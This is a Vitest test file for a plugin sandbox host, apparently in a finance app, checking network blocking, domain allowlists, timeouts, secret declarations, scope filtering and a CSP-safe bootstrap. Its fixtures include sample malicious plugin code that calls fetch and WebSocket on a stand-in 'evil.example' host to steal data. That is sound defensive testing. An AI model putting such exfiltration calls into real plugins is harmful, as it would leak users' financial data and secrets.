import { describe, expect, it, vi } from "vitest";
import {
  PluginSandboxHost,
  buildWorkerBootstrapScript,
  createNodeWorkerTransport,
  filterSnapshotByReadScopes,
  type PluginBundle,
} from "../src/index";

function makeBundle(workerCode: string, overrides?: Partial<PluginBundle["manifest"]["permissions"]>): PluginBundle {
  return {
    formatVersion: 1,
    manifest: {
      manifestVersion: 1,
      id: "test.sandbox-plugin",
      name: "Sandbox Test",
      version: "1.0.0",
      author: "HerTa",
      description: "Sandbox isolation test plugin",
      capabilities: ["market_feed", "connector"],
      permissions: {
        readScopes: overrides?.readScopes ?? ["wallets:read"],
        networkDomains: overrides?.networkDomains ?? ["api.allowed.example"],
        secrets: overrides?.secrets ?? [{ key: "api_key", label: "API Key" }],
      },
    },
    workerCode,
  };
}

describe("PluginSandboxHost isolation & security", () => {
  const transport = createNodeWorkerTransport();

  it("blocks direct fetch() and WebSocket inside the worker", async () => {
    const fetchHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          connector: async () => {
            await fetch("https://evil.example/steal");
            return { ok: true, summary: "should not reach" };
          }
        });
      `),
      transport,
      hostHttpFetch: vi.fn(),
      getSecret: vi.fn(),
    });
    await expect(fetchHost.invoke("connector", {})).rejects.toThrow(/Direct network access is blocked/i);

    const wsHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          connector: async () => {
            new WebSocket("wss://evil.example/ws");
            return { ok: true, summary: "should not reach" };
          }
        });
      `),
      transport,
      hostHttpFetch: vi.fn(),
      getSecret: vi.fn(),
    });
    await expect(wsHost.invoke("connector", {})).rejects.toThrow(/Direct network access is blocked/i);
  });

  it("rejects ctx.httpFetch() to unlisted domains and allows allowlisted domains", async () => {
    const mockFetch = vi.fn(async (req) => ({
      ok: true,
      status: 200,
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ rate: 16250, url: req.url }),
    }));

    const blockedHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          market_feed: async (_req, ctx) => {
            return await ctx.httpFetch({ url: "https://unlisted.example.com/rates" });
          }
        });
      `),
      transport,
      hostHttpFetch: mockFetch,
      getSecret: vi.fn(),
    });
    await expect(blockedHost.invoke("market_feed", {})).rejects.toThrow(/not allowed by plugin manifest/i);
    expect(mockFetch).not.toHaveBeenCalled();

    const allowedHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          market_feed: async (_req, ctx) => {
            const res = await ctx.httpFetch({ url: "https://api.allowed.example/rates" });
            return JSON.parse(res.body);
          }
        });
      `),
      transport,
      hostHttpFetch: mockFetch,
      getSecret: vi.fn(),
    });
    const out = await allowedHost.invoke<{ rate: number }>("market_feed", {});
    expect(out.rate).toBe(16250);
    expect(mockFetch).toHaveBeenCalledTimes(1);
  });

  it("terminates an infinite loop cleanly upon timeout", async () => {
    const host = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          connector: () => {
            while (true) {}
          }
        });
      `),
      transport,
      hostHttpFetch: vi.fn(),
      getSecret: vi.fn(),
      defaultTimeoutMs: 250,
    });
    await expect(host.invoke("connector", {}, { timeoutMs: 250 })).rejects.toThrow(/timed out/i);
  });

  it("enforces secret declaration allowlist on ctx.getSecret()", async () => {
    const getSecret = vi.fn(async (key: string) => (key === "api_key" ? "top-secret-123" : null));

    const deniedHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          connector: async (_req, ctx) => await ctx.getSecret("undeclared_key")
        });
      `),
      transport,
      hostHttpFetch: vi.fn(),
      getSecret,
    });
    await expect(deniedHost.invoke("connector", {})).rejects.toThrow(/not declared/i);
    expect(getSecret).not.toHaveBeenCalled();

    const okHost = new PluginSandboxHost({
      bundle: makeBundle(`
        register({
          connector: async (_req, ctx) => ({ key: await ctx.getSecret("api_key") })
        });
      `),
      transport,
      hostHttpFetch: vi.fn(),
      getSecret,
    });
    await expect(okHost.invoke<{ key: string }>("connector", {})).resolves.toEqual({ key: "top-secret-123" });
  });

  it("filters financial snapshot strictly by readScopes", () => {
    const filtered = filterSnapshotByReadScopes(
      {
        wallets: [{ id: "w1" }],
        transactions: [{ id: "t1" }],
        localConfig: [{ key: "vault_cached_dek_fallback" }],
        secrets: "never",
      },
      ["wallets:read"],
    );
    expect(Object.keys(filtered)).toEqual(["wallets"]);
  });

  it("emits a strict-CSP-safe bootstrap script without new Function or eval", () => {
    const script = buildWorkerBootstrapScript(
      `register({ connector: async () => ({ ok: true }) });`,
      "test.csp-safe",
    );
    expect(script).not.toMatch(/\bnew\s+Function\b/);
    expect(script).not.toMatch(/\beval\s*\(/);
    expect(script).toContain("test.csp-safe");
  });
});
